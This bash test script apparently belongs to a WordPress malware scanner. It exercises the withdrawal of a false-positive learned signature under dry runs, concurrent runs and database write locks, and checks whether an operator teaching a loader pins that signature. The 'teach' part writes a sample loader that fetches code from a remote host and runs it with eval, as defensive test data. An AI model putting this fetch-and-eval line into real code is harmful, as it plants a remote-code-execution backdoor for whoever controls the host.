#!/bin/bash
# SERV-43 round 3: the withdrawal's once-guard, and operator-teach takeover.
#
#   PART=once|teach  CACHE=/corpus/r5/zips  bash shd_once_teach.sh
#
# Both start the same way: 4.39.2 installed, no ClamAV, an account holding
# Elementor 4.4.2 / WooCommerce 11.3.1 / Wordfence 9.2.0 (known false
# positives), scanned so 4.39.2 learns from them. Then the candidate's code is
# copied over the install dir WITHOUT running install.sh, so the withdrawal
# has not run yet and can be driven by hand.
#
# once   dry runs never write the marker or touch the store; 6 concurrent
#        withdraws while a scan runs: exactly one does the work, one tombstone
#        per source, one event; then 2000 findings on listed files, timing the
#        write lock against a concurrent writer (busy_timeout is 10 s).
# teach  an operator teaches a real loader that shares an IOC host with a row
#        the scanner learned from a listed false positive. Does that pin the
#        false positive's whole source through the withdrawal?
# Prints counts and verdicts, never sample contents.
set -uo pipefail
PART="${PART:-once}"
SRC=/opt/serverscrub-src; DEST=/usr/local/serverscrub; DB="$DEST/database/serverscrub.db"
CLI="$DEST/backend/cli/serverscrub.php"; CACHE="${CACHE:-/corpus/r5/zips}"
LJ="$DEST/database/learned-signatures.json"
ACCT=acct6; WP=/home/$ACCT/public_html; P=$WP/wp-content/plugins; MU=$WP/wp-content/mu-plugins
FX=$SRC/tests/fixtures/self-healing-dropper

/usr/local/bin/seed-cpanel.sh 8 >/dev/null 2>&1; /usr/local/bin/seed-logs.sh >/dev/null 2>&1 || true
no_clam() {
    local a; a=$(mktemp -d)
    for b in /usr/local/cpanel/3rdparty/bin/clamscan /usr/local/cpanel/3rdparty/bin/clamdscan \
             /usr/bin/clamscan /usr/bin/clamdscan /usr/local/bin/clamscan /usr/local/bin/clamdscan; do
        [ -e $b ] && mv $b $a/
    done
}
wait_job() {
    local job=$1
    for i in $(seq 1 900); do [ "$(sqlite3 "$DB" "SELECT status FROM scan_jobs WHERE id=$job")" != running ] && break; sleep 1; done
    echo "  job $job: $(sqlite3 "$DB" "SELECT status||' files='||files_scanned FROM scan_jobs WHERE id=$job")"
}
scan() { php $CLI scan /home/$ACCT --full >/dev/null; wait_job "$(sqlite3 "$DB" "SELECT MAX(id) FROM scan_jobs")"; }
lsum() { python3 - "$LJ" <<'PY'
import json, sys, collections
try: d = json.load(open(sys.argv[1]))
except Exception: d = []
c = collections.Counter(r.get('kind') for r in d if not r.get('seed'))
t = collections.Counter(r.get('source_sha256') for r in d if r.get('kind') == 'forgotten')
print('  learned rows %d by kind %s; tombstoned sources %d, max tombstones per source %d'
      % (sum(c.values()), dict(c), len(t), max(t.values()) if t else 0))
PY
}
active() { sqlite3 "$DB" "SELECT status, COUNT(*) FROM threats WHERE threat_name LIKE '%self_healing_dropper%' GROUP BY status" | tr '\n' ' '; }
marker() { sqlite3 "$DB" "SELECT COUNT(*) FROM settings WHERE key LIKE 'withdrawn_fp:%'"; }

BASEDIR=$(mktemp -d); unzip -q "$SRC/dist/serverscrub-4.39.2.zip" -d "$BASEDIR"
( cd "$BASEDIR/serverscrub" && bash install.sh --mode standalone --admin-user admin --admin-pass dockertest-not-a-real-password ) >/tmp/i1.log 2>&1
echo "4.39.2 install exit $?"; no_clam
mkdir -p $P $MU
for pv in elementor.4.4.2 woocommerce.11.3.1 wordfence.9.2.0; do unzip -qo "$CACHE/$pv.zip" -d $P; done
chown -R $ACCT: $WP/wp-content
echo "== scan on 4.39.2"; scan; lsum; echo "  findings: $(active)"

echo "== candidate code copied over, install.sh NOT run"
for d in $(ls -A "$SRC"); do
    case "$d" in database|logs|quarantine|dist|tests|docs|python|php|.git|.gitattributes|.gitignore) continue;; esac
    cp -a "$SRC/$d" "$DEST/"
done
php $CLI status >/dev/null 2>&1 || true

if [ "$PART" = once ]; then
    s0=$(sha256sum "$LJ" | cut -c1-16); t0=$(sqlite3 "$DB" "SELECT group_concat(id||status) FROM threats")
    echo "== dry run x2"
    for i in 1 2; do php $CLI learned withdraw self_healing_dropper --dry-run 2>&1 | head -2 | sed 's/^/  /'; done
    echo "  marker rows after dry runs: $(marker)   store unchanged: $([ "$(sha256sum "$LJ" | cut -c1-16)" = "$s0" ] && echo yes || echo NO)   threats unchanged: $([ "$(sqlite3 "$DB" "SELECT group_concat(id||status) FROM threats")" = "$t0" ] && echo yes || echo NO)"

    echo "== 6 concurrent withdraws while a full scan runs"
    cp "$LJ" /tmp/learned.before.json; cp "$DB" /tmp/db.before   # for the lock test below
    php $CLI scan /home --full >/dev/null; job=$(sqlite3 "$DB" "SELECT MAX(id) FROM scan_jobs")
    sleep 2
    for i in 1 2 3 4 5 6; do ( php $CLI learned withdraw self_healing_dropper >/tmp/wd$i.out 2>&1; echo "exit $?" >> /tmp/wd$i.out ) & done
    wait
    for i in 1 2 3 4 5 6; do echo "  run $i: $(head -1 /tmp/wd$i.out | cut -c1-110) [$(tail -1 /tmp/wd$i.out)]"; done
    echo "  runs that did the work: $(grep -l '^Forgot' /tmp/wd?.out | wc -l)   already done: $(grep -l '^Already done' /tmp/wd?.out | wc -l)"
    echo "  busy/locked/failed messages: $(cat /tmp/wd?.out | grep -ciE 'busy|locked|failed|error')"
    echo "  rule_withdrawn events: $(sqlite3 "$DB" "SELECT COUNT(*) FROM security_events WHERE type='rule_withdrawn'" 2>/dev/null || echo '?')"
    echo "  marker rows: $(marker)"; lsum; echo "  findings: $(active)"
    wait_job $job
    echo "  scan job errors mentioning locks: $(grep -ciE 'database is locked|SQLITE_BUSY' $DEST/logs/*.log 2>/dev/null | awk -F: '{s+=$2} END {print s+0}')"
    echo "== dry run after the real run"
    php $CLI learned withdraw self_healing_dropper --dry-run 2>&1 | head -2 | sed 's/^/  /'
    echo "== integrity: $(sqlite3 "$DB" 'PRAGMA integrity_check;')   db-check: $(php $CLI db-check 2>&1 | tr '\n' ' ' | cut -c1-160)"

    echo "== write-lock duration: 2000 active findings on listed files, marker reset"
    cp /tmp/db.before "$DB"; cp /tmp/learned.before.json "$LJ"
    cols=$(sqlite3 "$DB" "SELECT group_concat(name) FROM pragma_table_info('threats') WHERE name<>'id'")
    seedid=$(sqlite3 "$DB" "SELECT MIN(id) FROM threats WHERE threat_name='SG.WP.self_healing_dropper' AND status='active'")
    sqlite3 "$DB" "WITH RECURSIVE n(i) AS (SELECT 1 UNION ALL SELECT i+1 FROM n WHERE i<2000)
                   INSERT INTO threats ($cols) SELECT $cols FROM threats, n WHERE threats.id=$seedid;"
    echo "  active findings now: $(active)"
    cat > /tmp/writer.php <<'PHP'
<?php
// A concurrent writer through the product's own Database class: one insert every 100 ms.
require '/usr/local/serverscrub/backend/config/config.php'; require '/usr/local/serverscrub/backend/lib/Database.php'; require '/usr/local/serverscrub/backend/lib/Logger.php';
$end = microtime(true) + (float)$argv[1]; $n = $fail = 0; $max = 0.0;
while (microtime(true) < $end) {
    $t = microtime(true);
    try { Database::query("INSERT OR REPLACE INTO settings (key, value) VALUES ('shakaal_writer', ?)", [(string)$n]); $n++; }
    catch (Throwable $e) { $fail++; fwrite(STDERR, $e->getMessage() . "\n"); }
    $max = max($max, microtime(true) - $t); usleep(100000);
}
printf("writer: %d ok, %d failed, slowest write %.2fs\n", $n, $fail, $max);
PHP
    php /tmp/writer.php 60 >/tmp/writer.out 2>/tmp/writer.err & wp=$!
    sleep 1
    t=$(date +%s%N); php $CLI learned withdraw self_healing_dropper 2>&1 | head -2 | sed 's/^/  /'
    echo "  withdraw wall time: $(( ($(date +%s%N) - t) / 1000000 )) ms"
    wait $wp; echo "  $(cat /tmp/writer.out)"; sort /tmp/writer.err | uniq -c | head -3 | sed 's/^/  stderr: /'
    echo "  findings: $(active)"
fi

if [ "$PART" = teach ]; then
    echo "== IOC rows the scanner learned from listed false-positive files"
    python3 - "$LJ" "$DEST/backend/data/withdrawn-false-positives.json" > /tmp/ioc.txt <<'PY'
import json, sys
rows = json.load(open(sys.argv[1])); k = json.load(open(sys.argv[2]))
def shas(o):
    if isinstance(o, dict):
        for kk, v in o.items():
            if isinstance(v, str) and len(v) == 64: yield v.lower()
            yield from shas(v)
    elif isinstance(o, list):
        for v in o: yield from shas(v)
known = set(shas(k))
for r in rows:
    if r.get('kind') == 'ioc' and str(r.get('source_sha256','')).lower() in known:
        print(r.get('value'), r.get('from'), str(r.get('example','')).split('/plugins/')[-1])
PY
    sed 's/^/  /' /tmp/ioc.txt | head -5; echo "  ($(wc -l < /tmp/ioc.txt) IOC rows from listed files)"
    host=$(head -1 /tmp/ioc.txt | cut -d' ' -f1)
    if [ -z "$host" ]; then echo "  no IOC row from a listed file; teach test not applicable"; exit 0; fi
    mkdir -p /root/evidence; f=/root/evidence/real-loader.php
    { cat $FX/a-db-dropin.txt; printf '\n$sg_r = file_get_contents("https://%s/u"); if ($sg_r) { eval($sg_r); }\n' "$host"; } > $f
    echo "== control: dry run before any teach"; php $CLI learned withdraw self_healing_dropper --dry-run 2>&1 | head -1 | sed "s/^/  /"
    echo "== operator teaches a real loader (db-dropin fixture plus a remote fetch-and-run from that IOC host)"
    php $CLI learn $f 2>&1 | head -2 | sed 's/^/  /'
    python3 - "$LJ" "$host" <<'PY'
import json, sys
for r in json.load(open(sys.argv[1])):
    if r.get('kind') == 'ioc' and r.get('value') == sys.argv[2]:
        print('  IOC row %s now from=%s source=%s example=%s' % (r['value'], r.get('from'), str(r.get('source_sha256'))[:12], str(r.get('example','')).split('/plugins/')[-1]))
PY
    echo "== withdrawal"
    php $CLI learned withdraw self_healing_dropper 2>&1 | head -2 | sed 's/^/  /'
    lsum
    echo "== rescan on candidate: learned findings on plugin files"
    scan
    sqlite3 "$DB" "SELECT '    '||threat_name||' | '||status||' | '||replace(file_path,'$P/','') FROM threats
                   WHERE scan_job_id=(SELECT MAX(id) FROM scan_jobs) AND threat_name LIKE 'SG.Learned.%'" | head -20
    echo "  SG.Learned findings this scan: $(sqlite3 "$DB" "SELECT COUNT(*) FROM threats WHERE scan_job_id=(SELECT MAX(id) FROM scan_jobs) AND threat_name LIKE 'SG.Learned.%'")"
fi
